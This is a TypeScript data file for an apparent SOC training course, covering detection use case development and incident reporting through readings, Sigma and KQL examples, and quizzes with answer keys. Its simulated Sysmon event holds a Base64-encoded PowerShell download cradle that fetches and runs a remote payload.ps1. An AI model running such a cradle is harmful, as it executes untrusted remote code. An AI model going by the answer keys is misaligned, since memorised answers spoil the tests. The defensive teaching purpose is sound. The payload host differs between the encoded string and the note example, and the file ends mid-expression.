import type { TelemetryEvent } from "@/lib/sim/types";

const rooms = [
  // ─── Room 1: Use Case Development ───────────────────────────────────────────
  {
    id: "use-case-development",
    title: "Use Case Development",
    description:
      "Learn how to build, test, document, and maintain detection use cases: the engine that powers every SOC alert. Go from raw threat idea to deployed Sigma rule.",
    difficulty: "advanced",
    category: "SIEM",
    estimatedMinutes: 50,
    xp: 155,
    icon: "📐",
    prerequisites: ["siem-fundamentals", "mitre-attack"],
    tasks: [
      // ── Reading 1 ─────────────────────────────────────────────────────────
      {
        type: "reading",
        id: "ucd-read-1",
        heading: "What Is a Use Case, and Why Does Every SOC Need Them?",
        content:
          `Imagine you manage security at a large museum. You can't watch every painting at once, so instead you set up specific, deliberate triggers: "If someone touches the painting, the alarm sounds." "If a door opens after midnight, a guard is paged." Each rule is a **use case**, a documented scenario with a clear trigger, a defined data source, and an expected response.\n\n` +
          `In a SOC, a **use case** (also called a detection use case or detection rule) is exactly the same concept applied to cybersecurity. It is a formally documented detection scenario that tells your SIEM: "If this specific pattern of behavior appears in these specific logs, create an alert of this severity and assign it to the on-call analyst."\n\n` +
          `Without use cases, a SIEM is just an expensive log storage system. With well-crafted use cases, it becomes a 24/7 watchdog that never blinks.\n\n` +
          `**What makes up a use case?**\n\n` +
          `Every use case has six core components:\n\n` +
          `- **Hypothesis**: A plain-English statement of what attacker behavior you are trying to detect. Example: "An attacker using PowerShell with Base64 encoding to run hidden commands."\n` +
          `- **Data Source**: Which logs feed this detection. Example: Windows Sysmon process creation logs, EDR telemetry.\n` +
          `- **Detection Logic**: The actual filter or query, the rules written in your SIEM's query language or as a Sigma rule.\n` +
          `- **Severity**: How dangerous is this if it's real? (Critical, High, Medium, Low)\n` +
          `- **Response Playbook**: What should the analyst do when this fires? (Investigate → isolate → escalate?)\n` +
          `- **Exceptions / Suppressions**: Known-good patterns that should NOT trigger an alert (e.g., your IT team runs encoded PowerShell legitimately during patching).\n\n` +
          `**The Use Case Lifecycle**\n\n` +
          `Use cases don't just appear: they go through a structured lifecycle:\n\n` +
          `1. **Identify the Threat**: Start with a real threat relevant to your organization. Example: ransomware groups targeting your industry.\n` +
          `2. **Map to a Data Source**: Which logs would capture this behavior? If you don't have the right logs, you can't detect it.\n` +
          `3. **Write Detection Logic**: Draft the query or rule.\n` +
          `4. **Test with Real Data**: Run the rule against historical logs or synthetic attack data. Does it catch the attack? Does it generate too many false positives?\n` +
          `5. **Tune**: Adjust thresholds, add exceptions, refine conditions.\n` +
          `6. **Document**: Write it up formally in the Use Case Registry.\n` +
          `7. **Deploy**: Push to production SIEM.\n` +
          `8. **Maintain**: Revisit when the environment changes, new log sources arrive, or the attack technique evolves.\n\n` +
          `**Why "if it's not documented, it doesn't exist"**\n\n` +
          `A use case that lives only in one analyst's head is a liability. When that analyst leaves, the detection disappears with them. A Use Case Registry (a shared document or database tracking every detection your SOC runs) ensures continuity, auditability, and the ability to answer a simple but critical question: "Are we detecting this threat?"\n\n` +
          `Think of the registry as your museum's master alarm list. Any guard, any night, can open the binder and see exactly what each alarm does and what to do when it triggers.`,
        checkpoint: {
          question: "A new use case has a hypothesis, a data source, a query, a severity and a playbook link, but nothing else. IT patches every Tuesday night with encoded PowerShell. Which missing component will cause trouble first?",
          options: [
            "Exceptions / Suppressions: the patch run will fire the rule every Tuesday",
            "Response Playbook: the analyst will not know what to do when it fires",
            "Severity: nobody will know how urgent the alert is when it arrives",
            "Data Source: the rule cannot see PowerShell without a second log feed",
          ],
          answer: 0,
          explanation:
            "The use case already has a playbook, a severity and a data source, so the only missing component is Exceptions / Suppressions. Without one, the known-good patching run matches the logic and fires every Tuesday, burying the queue in alerts that analysts learn to ignore. Write the exception narrowly, for the patch tool's account, parent process and host group, so an attacker using encoded PowerShell outside that pattern still alerts.",
        },
      },
      // ── Question 1 ────────────────────────────────────────────────────────
      {
        type: "question",
        id: "ucd-q1",
        question:
          "A SOC analyst writes a detection rule in their SIEM's query language but never documents it anywhere. Six months later, the analyst leaves the company. What is the PRIMARY risk?",
        options: [
          "The SIEM purges rules with no documented owner once the creating account is deactivated, so the detection stops running",
          "Detection coverage is lost with the analyst, because the logic, purpose and tuning were never formalized in a Use Case Registry",
          "The rule's alerts will route to the departed analyst's deactivated mailbox, so every future alert is silently dropped",
          "Other analysts will edit the rule without understanding it and push a conflicting version that overloads the SIEM",
        ],
        answer: 1,
        explanation:
          "The reading's point is “if it's not documented, it doesn't exist”: when the author leaves, nobody knows the rule exists, what it is for, or how to maintain it. As the environment changes, it decays unnoticed, and nobody can answer “are we detecting this threat?”. The other options invent platform behavior. “The SIEM purges rules with no documented owner” and “alerts will route to the departed analyst's deactivated mailbox” are not how SIEM rules work, and neither is the risk the reading describes. “Other analysts will edit the rule ... overloads the SIEM” is a change-control worry, not the loss of knowledge that undocumented rules cause.",
        xp: 20,
      },
      // ── Reading 2 ─────────────────────────────────────────────────────────
      {
        type: "reading",
        id: "ucd-read-2",
        heading: "MITRE ATT&CK as a Use Case Framework and Writing Sigma Rules",
        content:
          `Think of **MITRE ATT&CK** as the world's most comprehensive cookbook for attacker behavior. Just as a chef's cookbook catalogs every known recipe, ATT&CK catalogs every known attacker technique, from how they first get into a network (Initial Access) to how they steal data and leave (Exfiltration). As of ATT&CK v20 (October 2026), the Enterprise matrix covers 15 tactics and over 200 techniques.\n\n` +
          `For use case developers, ATT&CK is the starting point for almost every detection. Instead of guessing what to detect, you can systematically walk through the matrix and ask: "For each technique an attacker might use against us, do we have a detection use case?"\n\n` +
          `**Prioritizing Use Cases with ATT&CK**\n\n` +
          `You can't build a use case for every single ATT&CK technique. There are too many, and you may not have the right log sources for all of them. Prioritization matters:\n\n` +
          `- **Threat intelligence**: Which techniques are the threat groups targeting your industry actually using? A bank should prioritize FIN7 techniques; a hospital should prioritize ransomware groups that target healthcare.\n` +
          `- **Your existing visibility**: You can only detect what you can see. Prioritize techniques that your current log sources can observe.\n` +
          `- **Highest impact**: A technique that leads directly to ransomware deployment or data theft deserves more detection coverage than a low-impact reconnaissance technique.\n\n` +
          `**Mapping What You See to a Technique**\n\n` +
          `To tag a detection, name the behavior behind the observable, then look up the technique for that behavior:\n\n` +
          `- **Hiding a command** by encoding it is obfuscation: T1027.010, Command Obfuscation.\n` +
          `- **Stealing credentials from memory** by opening LSASS, the Windows process that holds logon credentials: T1003.001, LSASS Memory.\n` +
          `- **Password spraying**, trying one password across many accounts: T1110.003.\n` +
          `- **Running a program through Windows Task Scheduler**, which attackers often point at a file in a temp folder: T1053.005, Scheduled Task.\n` +
          `- **Command and control over web traffic**, where malware makes small, regular HTTPS check-ins to one host: T1071.001, Web Protocols.\n\n` +
          `One observable can carry two tags. Encoded PowerShell is T1027.010 for the hiding and T1059.001 (PowerShell) for the interpreter running it, so a rule written about the execution tags T1059.001, while mapping the Base64 argument on its own points to T1027.010. Both are correct: the tag follows the behavior you are describing.\n\n` +
          `**Context Changes the Priority**\n\n` +
          `The same match can matter more or less depending on where it ran. Legitimate enterprise scripts normally run from known script or application folders, while ordinary accounts can usually write to a temp folder, so attackers stage files there. A shell such as cmd.exe launching hidden, encoded PowerShell from a temp directory is a common attacker staging chain, and it deserves a higher priority than the encoded flag alone.\n\n` +
          `**Sigma Rules: Vendor-Neutral Detection Logic**\n\n` +
          `One of the biggest problems in detection engineering is vendor lock-in: you write a detection rule in Splunk's SPL query language, and now it's useless if you switch to Microsoft Sentinel (which uses KQL) or Elastic (which uses KQL, EQL or ES|QL). Enter **Sigma**.\n\n` +
          `Sigma is an open, vendor-neutral rule format written in YAML. A Sigma rule describes detection logic in abstract terms, and converter tools (pySigma, usually through the sigma-cli command line tool) translate it into the query language of your specific SIEM.\n\nConversion runs through a backend for the target SIEM and a processing pipeline that maps Sigma's generic field names, such as Image and CommandLine, to the field names of your data, such as FileName and ProcessCommandLine in DeviceProcessEvents. When a rule converts cleanly but returns nothing on one SIEM, check that pipeline's field mapping for the rule's logsource first.\n\n` +
          `A basic Sigma rule has these sections:\n\n` +
          `- **title**: Human-readable name (e.g., "Encoded PowerShell Command Execution")\n` +
          `- **id**: A unique UUID for tracking\n` +
          `- **status**: experimental, test or stable (plus deprecated and unsupported for retired rules)\n` +
          `- **description**: What the rule detects\n` +
          `- **references**: CVE links and blog posts about the threat\n` +
          `- **tags**: the ATT&CK mapping, such as attack.execution and attack.t1059.001\n` +
          `- **logsource**: Which product/category/service the logs come from\n` +
          `- **detection**: The actual logic, what field values trigger the alert\n` +
          `- **falsepositives**: Known benign triggers to be aware of\n` +
          `- **level**: critical / high / medium / low\n\n` +
          `**Testing Use Cases with Real Attack Data**\n\n` +
          `Writing a rule is only half the job. Before you deploy to production, you must test it:\n\n` +
          `- **Unit testing**: Run the rule against a small dataset where you know the ground truth (attacks that should fire, benign events that should not).\n` +
          `- **Red team exercises**: Have your red team or penetration testers simulate the attack. Did your rule fire? If not, why not?\n` +
          `- **Purple team exercises**: Red team + Blue team working together, the red team performs each ATT&CK technique deliberately, and the blue team checks whether their rules caught it in near-real-time.\n` +
          `- **Replay testing**: Collect real attack logs from past incidents or public threat research datasets and replay them through your detection pipeline.\n\n` +
          `A use case that has never been tested against real attack data is just a hypothesis. Testing is what turns it into a reliable detection.`,
        codeExample:
          "SIGMA RULE: ENCODED POWERSHELL (T1059.001)\n" +
          "=======================================================\n" +
          "title: Encoded PowerShell Command Execution\n" +
          "id: 6f1c2a9e-3b7d-4e58-9a10-5c2d8e4b7a31\n" +
          "status: experimental\n" +
          "description: PowerShell started with a Base64 command\n" +
          "references:\n" +
          "  - https://attack.mitre.org/techniques/T1059/001/\n" +
          "tags:\n" +
          "  - attack.execution\n" +
          "  - attack.t1059.001\n" +
          "logsource:\n" +
          "  category: process_creation\n" +
          "  product: windows\n" +
          "detection:\n" +
          "  selection:\n" +
          "    Image|endswith: '\\powershell.exe'\n" +
          "    CommandLine|contains:\n" +
          "      - ' -enc '\n" +
          "      - ' -EncodedCommand '\n" +
          "  condition: selection\n" +
          "falsepositives:\n" +
          "  - IT patching tool that runs encoded PowerShell\n" +
          "level: high\n" +
          "\n" +
          "|endswith and |contains are value modifiers: they change\n" +
          "how the field is compared. The condition names which\n" +
          "selection blocks must match for the rule to fire.\n" +
          "=======================================================\n\n" +
          "THE SAME LOGIC AFTER CONVERSION TO KQL\n" +
          "=======================================================\n" +
          "DeviceProcessEvents\n" +
          "| where FileName =~ \"powershell.exe\"\n" +
          "| where ProcessCommandLine has_any (\" -enc \", \" -EncodedCommand \")\n" +
          "=======================================================",
        checkpoint: {
          question: "Your Sigma rule converts cleanly for Splunk and finds the test attack there, but the Sentinel version returns nothing on the same attack. What do you check first?",
          options: [
            "The field mapping of the rule's logsource in the Sentinel backend's processing pipeline",
            "The status line, because experimental rules are skipped by the Sentinel converter",
            "The ATT&CK tags, because Sentinel drops rules whose technique ID it does not know",
            "The level line, because Sentinel only runs converted rules marked high or critical",
          ],
          answer: 0,
          explanation:
            "The same logic found the attack in Splunk, so the detection idea works; what differs is how Sigma's generic fields were mapped to Sentinel's columns. If the pipeline left Image or CommandLine unmapped, the KQL filters on columns that do not exist and returns nothing. Status, tags and level are metadata: converters carry them into the rule's description or properties, and none of them stops the query from matching.",
        },
      },
      // ── Question 2 ────────────────────────────────────────────────────────
      {
        type: "question",
        id: "ucd-q2",
        question:
          "You are writing the Sigma version of the Encoded PowerShell use case. Your IT team legitimately runs encoded PowerShell during patching, and you want analysts to know to rule that out first, WITHOUT changing what the rule matches. Which Sigma section does this go in?",
        options: [
          "detection: add the patching scripts there so the rule records them as known activity",
          "falsepositives: list the IT patching scripts as a known benign trigger to check first",
          "references: link the IT patching runbook so analysts can look up the scripts later",
          "logsource: scope the rule to the IT team's patch servers so their logs are labeled",
        ],
        answer: 1,
        explanation:
          "Reading 2 defines `falsepositives` as known benign triggers to be aware of: documentation for the analyst that leaves the matching logic untouched. “detection” is where the field values that trigger the alert live, so anything placed there changes what fires, which the stem rules out. “references” holds CVE links and blog posts about the threat (the ATT&CK mapping goes in tags), not triage guidance. “logsource” selects which product or category of logs the rule searches; changing it would alter (and here, break) what the rule matches.",
        xp: 20,
      },
      // ── Matching Task — ATT&CK Technique to Use Case ─────────────────────────
      {
        type: "matching" as const,
        id: "ucd-m1",
        heading: "Match the Observable Behavior to its ATT&CK Technique",
        instructions: "A well-built use case starts with an observable behavior and maps it to an ATT&CK technique. Match each detection observable on the left to the correct ATT&CK technique ID on the right.",
        pairs: [
          {
            id: "ps_enc",
            left: "PowerShell launched with Base64 argument (-enc or -EncodedCommand)",
            right: "T1027.010",
          },
          {
            id: "lsass",
            left: "Process opening a full-access handle to LSASS.exe memory (GrantedAccess 0x1FFFFF = PROCESS_ALL_ACCESS)",
            right: "T1003.001",
          },
          {
            id: "spray",
            left: "Single password attempted against 50+ different accounts within 10 minutes",
            right: "T1110.003",
          },
          {
            id: "sched",
            left: "New scheduled task created with action path inside %TEMP% or %APPDATA%",
            right: "T1053.005",
          },
          {
            id: "beacon",
            left: "Outbound HTTPS to same destination every 4-5 minutes with tiny payload size",
            right: "T1071.001",
          },
        ],
        explanation: "Mapping observables to ATT&CK techniques is the foundation of use case development. A good use case starts with 'what can I actually see in logs?' and maps that observable to ATT&CK. This matters because: (1) it tells you whether you have log coverage for that technique; (2) it enables MITRE ATT&CK Navigator heatmaps showing your detection gaps; (3) it provides standardized language for reporting across teams. The mapping is not always 1:1: some techniques (like T1059 Command and Scripting Interpreter) appear in dozens of use cases depending on the specific command interpreter used. The encoded-PowerShell observable is an example: the obfuscation itself maps to T1027.010, while the same use case (UC-ENDPOINT-0089 in the log analysis) is also tagged T1059.001 for the PowerShell execution it rides on, both tags are correct.",
        xp: 40,
      },
      // ── Reading 3 ─────────────────────────────────────────────────────────
      {
        type: "reading",
        id: "ucd-read-3",
        heading: "Maintaining Use Cases Over Time",
        content:
          `Here's a problem every SOC eventually faces: a use case that worked perfectly six months ago is now generating hundreds of false positives, or worse, silently missing real attacks. Why? Because **environments change**.\n\n` +
          `Think of your detection rules like the smoke detectors in a building. When the building was first constructed, they were installed in the right places and configured correctly. But over the years, the building changes: new kitchens are added, ventilation patterns shift, and the old detectors start going off every time someone makes toast. Someone needs to regularly check whether the detectors are still in the right places and properly calibrated.\n\n` +
          `**Reasons Use Cases Decay**\n\n` +
          `- **New log sources added**: Your organization deploys a new endpoint security tool. Its logs have different field names than the old tool. Detection rules that relied on the old field names break silently.\n` +
          `- **New software deployed**: A new business application runs legitimate processes that look exactly like the attacker behavior your rule was designed to catch.\n` +
          `- **Organizational changes**: A merger brings in thousands of new users, new IP ranges, and new patterns of activity that weren't in the baseline when the rule was tuned.\n` +
          `- **Attacker technique evolution**: Attackers read the same security blog posts you do. If a detection technique is published publicly, sophisticated groups will modify their tools to evade it.\n` +
          `- **Threshold drift**: A rule that fires when more than 5 failed logins occur in 10 minutes may have been fine when you had 200 users. With 2,000 users, you may need to adjust the thresholds or add per-account rather than global counting.\n\n` +
          `**Use Case Maintenance Best Practices**\n\n` +
          `- **Quarterly reviews**: Set a calendar reminder every quarter to review your top-50 use cases. Are they still firing correctly? Are false positive rates acceptable?\n` +
          `- **Track false positive rates**: If a rule fires 100 times a week and 99 of those are false positives, it is actively harming your SOC by wasting analyst time. Document FP rates in the Use Case Registry.\n` +
          `- **Subscribe to threat intelligence**: When a new attacker group emerges or a new technique is published, trigger a review of related use cases.\n` +
          `- **Post-incident review**: After every real incident, ask: "Did our use cases catch this? Which ones fired? Which ones should have fired but didn't?" Use incidents as a forcing function to improve coverage.\n` +
          `- **Version control your rules**: Store Sigma rules in a git repository. This gives you a complete history of changes, the ability to roll back a broken rule, and the ability to review who changed what.\n\n` +
          `**The Use Case Registry**\n\n` +
          `Your Use Case Registry should track, at minimum:\n\n` +
          `- Unique rule ID (e.g., UC-ENDPOINT-0089)\n` +
          `- Rule name and description\n` +
          `- MITRE ATT&CK technique(s) it covers\n` +
          `- Data sources required\n` +
          `- Current status (active, disabled, in-testing)\n` +
          `- Severity and priority\n` +
          `- False positive rate (weekly average)\n` +
          `- Last reviewed date\n` +
          `- Owner (who is responsible for maintaining this rule)\n` +
          `- Linked playbook or runbook\n\n` +
          `A well-maintained Use Case Registry is one of the clearest signs of a mature SOC. When an auditor or executive asks "Are you detecting technique X?", you can answer immediately: yes, rule UC-ENDPOINT-0089 covers it, it was last tested on this date, and it fires with this accuracy.`,
      },
      // ── Question 3 ────────────────────────────────────────────────────────
      {
        type: "question",
        id: "ucd-q3",
        question:
          "Your use case for detecting brute-force attacks fires when 5 failed logins occur within 10 minutes from a single account. After a company merger, the rule now generates 500 false-positive alerts per day, all from legitimate password resets for newly onboarded users. What should you do FIRST?",
        options: [
          "Disable the rule for the duration of the onboarding wave, then re-enable it once password-reset volume returns to normal",
          "Route the daily alert batch to Tier 3 for manual review until the merger's onboarding wave completes and volume subsides",
          "Tune the rule: add a scoped exception for the onboarding reset process or adjust the threshold, keeping it live",
          "Rewrite the detection from scratch with a fixed threshold of 50 failures, and retire the original use case immediately",
        ],
        answer: 2,
        explanation:
          "A merger is one of the reading's named causes of use-case decay, and the lifecycle's answer is to tune: a scoped exception for the onboarding reset flow, or an adjusted threshold, keeps the detection running. “Disable the rule for the duration of the onboarding wave” leaves you blind to real brute force exactly when new, unfamiliar accounts are most exposed. “Route the daily alert batch to Tier 3” buries senior analysts in 500 known false positives instead of fixing the cause. “Rewrite the detection from scratch with a fixed threshold of 50” overcorrects: a fixed 50 would miss most real attacks, and an untested rewrite skips the lifecycle.",
        xp: 25,
      },
      // ── Log Analysis ──────────────────────────────────────────────────────
      {
        type: "log_analysis",
        id: "ucd-log-1",
        heading: "Analyzing an Alert from a Newly Deployed Use Case",
        context:
          "Your team just deployed a new use case called 'Encoded PowerShell Execution' (rule ID: UC-ENDPOINT-0089, severity Medium). Minutes after deployment, it fires on a workstation. The alert was raised on the Sysmon process-creation event below (Event ID 1, as Winlogbeat ships it). Examine the event and answer the questions about the alert.",
        event: {
          id: "evt-ucd-001",
          vendor: "Microsoft Sysmon",
          ts: "2026-06-24T09:14:37.882Z",
          source: "siem",
          event_type: "process_create",
          hostname: "WS-FINANCE-042",
          severity: "medium",
          raw: {
            "@timestamp": "2026-06-24T09:14:37.882Z",
            "event.code": "1",
            "winlog.channel": "Microsoft-Windows-Sysmon/Operational",
            "winlog.provider_name": "Microsoft-Windows-Sysmon",
            "winlog.computer_name": "WS-FINANCE-042.corp.local",
            "winlog.event_data.RuleName": "-",
            "winlog.event_data.UtcTime": "2026-06-24 09:14:37.882",
            "winlog.event_data.ProcessGuid": "{6b1f0e2a-91c4-6679-3d12-000000004a00}",
            "winlog.event_data.ProcessId": "9248",
            "winlog.event_data.Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "winlog.event_data.OriginalFileName": "PowerShell.EXE",
            "winlog.event_data.CommandLine":
              "powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADEALgAxADAAMAAvAHAAYQB5AGwAbwBhAGQALgBwAHMAMQAnACkA",
            "winlog.event_data.CurrentDirectory": "C:\\Windows\\Temp\\",
            "winlog.event_data.User": "CORP\\m.torres",
            "winlog.event_data.LogonId": "0x5a2c11",
            "winlog.event_data.IntegrityLevel": "Medium",
            "winlog.event_data.Hashes": "SHA256=9785001B0DCF755EDDB8AF294A373C0B87B2498660F724E76C4D53F9C217C7A3",
            "winlog.event_data.ParentProcessGuid": "{6b1f0e2a-91bf-6679-3b12-000000004a00}",
            "winlog.event_data.ParentProcessId": "8812",
            "winlog.event_data.ParentImage": "C:\\Windows\\System32\\cmd.exe",
            "winlog.event_data.ParentCommandLine": "C:\\Windows\\system32\\cmd.exe /c C:\\Windows\\Temp\\run.cmd",
          },
        } as TelemetryEvent,
        questions: [
          {
            question:
              "Triage later shows that your IT patching tool also launches encoded PowerShell on every workstation each Tuesday, flooding UC-ENDPOINT-0089. Which suppression cuts that noise WITHOUT blinding the rule to an alert like this one?",
            options: [
              "Suppress any alert where the parent process is cmd.exe, since patching scripts are usually started from a shell",
              "Suppress alerts from hosts outside the IT department, since only IT is expected to run encoded PowerShell",
              "Suppress alerts whose command line includes -WindowStyle Hidden, since patch jobs run without a visible window",
              "Suppress only the patching tool's own parent process and service account, scoped to its patch window",
            ],
            answer: 3,
            explanation:
              "A good exception describes the known-good activity as narrowly as possible: the patch tool's specific parent process and account, inside its window. Anything else still alerts, including this event. “Parent process is cmd.exe” would silence this very alert, whose parent is cmd.exe. “Hosts outside the IT department” is backwards: it would suppress WS-FINANCE-042, where this alert fired. “-WindowStyle Hidden” would also hide this event, which uses exactly that flag. Every exclusion is a potential blind spot, so it should be scoped to what was observed and documented in the registry.",
            xp: 25,
          },
          {
            question:
              "The process is running from C:\\Windows\\Temp and its parent is cmd.exe. Why does this combination increase the severity of this alert?",
            options: [
              "Running from C:\\Windows\\Temp shows the process already holds admin rights, so privilege escalation has happened",
              "A cmd.exe parent shows the user typed this at a prompt by hand, which points to a deliberate insider action",
              "Real scripts rarely run from Temp, and cmd.exe starting hidden, encoded PowerShell is a common staging chain",
              "Temp is where browsers save downloads, so the working directory proves the user opened a phishing attachment",
            ],
            answer: 2,
            explanation:
              "Legitimate enterprise scripts run from known script or application folders. A writable Temp directory plus a cmd.exe parent launching hidden, encoded PowerShell is a common attacker staging chain, so the context raises confidence beyond the -enc match alone. “Already holds admin rights” is wrong: ordinary users can write to and run from Temp, which is exactly why attackers use it. “Typed this at a prompt by hand” misreads the parent: scripts, macros and droppers start cmd.exe all the time. “Temp is where browsers save downloads” is false. Browsers use the user's Downloads folder, and the working directory alone proves nothing about phishing.",
            xp: 25,
          },
        ],
      },
    ],
  },

  // ─── Room 2: Reporting & Documentation ──────────────────────────────────────
  {
    id: "reporting-documentation",
    title: "Reporting & Documentation",
    description:
      "Master the art of SOC documentation: incident tickets, shift handovers, management reports, and the key metrics that show whether your SOC is performing.",
    difficulty: "intermediate",
    category: "SOC Operations",
    estimatedMinutes: 35,
    xp: 115,
    icon: "📝",
    prerequisites: ["alert-triage", "soc-structure"],
    tasks: [
      // ── Reading 1 ─────────────────────────────────────────────────────────
      {
        type: "reading",
        id: "rep-read-1",
        heading: "Why Documentation Is the SOC's Most Important Habit",
        content:
          `Imagine two doctors. The first doctor treats a patient, figures out the diagnosis, gives the right medication, but writes nothing down. When a different doctor sees the same patient next week, they have to start from scratch. The second doctor documents everything: symptoms, tests, diagnosis, treatment, and follow-up plan. When any doctor in the hospital sees this patient later, they have the full picture instantly.\n\n` +
          `In a SOC, **documentation is the equivalent of the medical record**. If an analyst investigates an alert, finds it's a real attack, takes action, but writes nothing down, then for all practical purposes, it didn't happen. There's no audit trail, no knowledge transfer, no way for a colleague on the next shift to pick up where they left off.\n\n` +
          `There's a saying that's become standard in the security world: **"If it's not documented, it didn't happen."** This matters for several concrete reasons:\n\n` +
          `- **Legal and regulatory compliance**: If you're ever involved in a breach notification, a lawsuit, or a regulatory audit, investigators will want to see your incident records. Without documentation, you have no evidence of what you did.\n` +
          `- **Shift continuity**: SOC analysts work in shifts, 8-hour, 10-hour, or 12-hour rotations. Without a proper handover record, critical context is lost every time the shift changes.\n` +
          `- **Knowledge transfer**: When a junior analyst investigates a complex attack, detailed notes allow senior analysts to review the work and junior analysts to learn from the feedback.\n` +
          `- **Trend analysis**: Documented incidents reveal patterns over time. If you see the same phishing campaign targeting your users three times in a month, documentation is what lets you spot that pattern.\n\n` +
          `**The Anatomy of an Incident Ticket**\n\n` +
          `Every SOC uses a ticketing system (common ones include ServiceNow, Jira, TheHive, and Splunk SOAR). When an alert is escalated to an incident, a ticket is created. A well-written incident ticket contains:\n\n` +
          `- **Incident ID**: A unique identifier (e.g., INC-2026-4892) for tracking\n` +
          `- **Severity**: How serious is this? (P1/Critical, P2/High, P3/Medium, P4/Low)\n` +
          `- **Category**: Type of incident (Malware, Phishing, Unauthorized Access, Data Exfiltration, etc.)\n` +
          `- **Timeline**: Every action taken, with exact timestamps\n` +
          `- **Affected Systems**: Hostnames, IP addresses, user accounts involved\n` +
          `- **Indicators of Compromise (IOCs)**: Malicious file hashes, IP addresses, domains found\n` +
          `- **Actions Taken**: What did the analyst do? (Isolated host, blocked IP, reset password, etc.)\n` +
          `- **Root Cause**: What was the original source? (Phishing email, unpatched vulnerability, stolen credentials?)\n` +
          `- **Resolution**: How was the incident closed?\n` +
          `- **Lessons Learned**: What could be done better next time?\n\n` +
          `**Writing Good Analyst Notes**\n\n` +
          `The gold standard for analyst notes answers: **Who? What? When? Where? Why? How?**: the same questions a journalist would ask. Example of a bad note: "Investigated alert. Looks malicious." Example of a good note: "At 09:14 UTC, WS-FINANCE-042 (user: m.torres) executed an encoded PowerShell command spawned by cmd.exe from C:\\Windows\\Temp. The Base64 payload decoded to a download cradle fetching from 203.0.113.100/payload.ps1. Isolated the host at 09:31 UTC pending malware analysis."`,
        checkpoint: {
          question: "An analyst isolates an infected host and stops the attack, but writes nothing in the ticket. Based on the reading, why is this treated as a serious failure even though the threat is gone?",
          options: [
            "With no record there is no audit trail, evidence or handover, so in practice the response did not happen",
            "The containment is not technically complete until a ticket entry confirms the host isolation",
            "It only distorts the shift's KPI dashboard, since uncounted incidents make the alert volume look lower",
            "It breaks the rule that a contained incident needs a verbal handover to the shift lead before closure",
          ],
          answer: 0,
          explanation:
            "The reading's rule is “if it's not documented, it didn't happen”: without a written record there is no audit trail or legal evidence, no shift continuity and no knowledge transfer. Containment is a technical state of the host, not something a ticket entry completes. The KPI effect is real but minor next to the lost evidence and context. The reading never says a verbal handover replaces documentation; the handover itself is a written report.",
        },
      },
      // ── Question 1 ────────────────────────────────────────────────────────
      {
        type: "question",
        id: "rep-q1",
        question:
          "An analyst responds to a ransomware incident, successfully contains it, and closes the ticket with only the note: 'Ransomware. Cleaned up.' What is the PRIMARY problem with this documentation?",
        options: [
          "It does not name the ransomware family, which the ticket needs before the incident can be categorized",
          "It records no timeline, affected systems, IOCs, actions or root cause, so the record cannot be audited",
          "It belongs in the shift handover report instead, since a contained incident no longer needs a full ticket",
          "It lacks the plain-language executive summary, which has to be written into the ticket before closure",
        ],
        answer: 1,
        explanation:
          "A ticket note must answer Who, What, When, Where, Why and How. “Ransomware. Cleaned up.” answers none of them, so auditors, legal and the next analyst have no usable record. The ransomware family is a useful detail, but the category (Malware) can be set without it, and its absence is not the main gap. Contained incidents still need a full ticket; the handover report only summarizes open work. The executive summary is a separate management deliverable for significant incidents, not a field of the ticket note.",
        xp: 15,
      },
      // ── Reading 2 ─────────────────────────────────────────────────────────
      {
        type: "reading",
        id: "rep-read-2",
        heading: "SOC Metrics, KPIs, and the Shift Handover Report",
        content:
          `Think of a car's dashboard. It doesn't tell you every mechanical detail of the engine. It gives you the key numbers you need to make decisions: speed, fuel level, engine temperature. If any of those numbers goes into the red, you know there's a problem that needs attention.\n\n` +
          `SOC managers need the same kind of dashboard. They use **Key Performance Indicators (KPIs)**: specific, measurable numbers that tell them at a glance whether the SOC is functioning well.\n\n` +
          `**The Most Important SOC KPIs**\n\n` +
          `- **MTTD, Mean Time to Detect**: How long, on average, from when an attack begins until your SOC detects it. Lower is better. Many mature SOCs set targets in hours, not days, for high-severity threats; ask what was measured before comparing.\n` +
          `- **MTTR, Mean Time to Respond**: How long from when an alert is detected until the analyst takes the first containment action. Some teams use MTTR for Mean Time to Resolve instead, meaning until the incident is fully closed, so always ask which definition a report uses. Lower is better.\n` +
          `- **Alert Volume**: How many alerts did the SIEM generate? Increasing alert volume may indicate a new attack campaign, or too many noisy rules.\n` +
          `- **False Positive (FP) Rate**: What percentage of alerts turned out to be non-malicious? An FP rate above 90% is a sign of poorly tuned detection rules. Analyst time is being wasted.\n` +
          `- **Escalation Rate**: What percentage of Tier 1 tickets were escalated to Tier 2? Unusually high escalation rates may indicate Tier 1 needs more training.\n` +
          `- **Open Tickets**: How many incidents are currently unresolved? A growing backlog is a warning sign.\n` +
          `- **SLA Compliance**: Are you meeting your Service Level Agreement commitments? (e.g., P1 incidents must be acknowledged within 15 minutes). A breached SLA is itself a reportable finding. Many SOCs' procedures do not let the assigned analyst close a breached ticket alone: the breach is recorded in the ticket and a shift lead or SOC manager signs off before closure, even when the underlying incident is fully contained. This room's SOC works that way.\n\n` +
          `**The Shift Handover Report**\n\n` +
          `At the end of every shift, the outgoing analyst writes a **Shift Handover Report** for the incoming team. Think of it like a relay race. You don't just drop the baton, you make sure the next runner knows exactly where they are and what they're running toward.\n\n` +
          `A good shift handover report covers:\n\n` +
          `- **Summary of the shift**: How many alerts? Any major incidents?\n` +
          `- **Open cases**: List of all unresolved tickets with their current status and what was done\n` +
          `- **Things to watch**: Patterns or suspicious activity that didn't rise to the level of an incident but deserves monitoring\n` +
          `- **Environmental notes**: Any planned maintenance, known outages, or system changes that may generate benign alerts (benign true positives: real, authorized activity that rules will correctly flag)\n` +
          `- **Handover items**: Any specific tasks for the incoming shift ("Please follow up with the IT team about host isolation for INC-2026-4892")\n\n` +
          `**Writing for Management: The Executive Summary**\n\n` +
          `When a significant incident occurs, leadership needs to be informed, but they don't need (or want) every technical detail. An executive summary has two layers:\n\n` +
          `1. **Executive Summary (1 page)**: Written in plain language. What happened? What was affected? What did we do? What is the current risk? What are we doing to prevent it from happening again?\n` +
          `2. **Technical Appendix**: Full details for security staff, timeline, IOCs, forensic findings, log evidence.\n\n` +
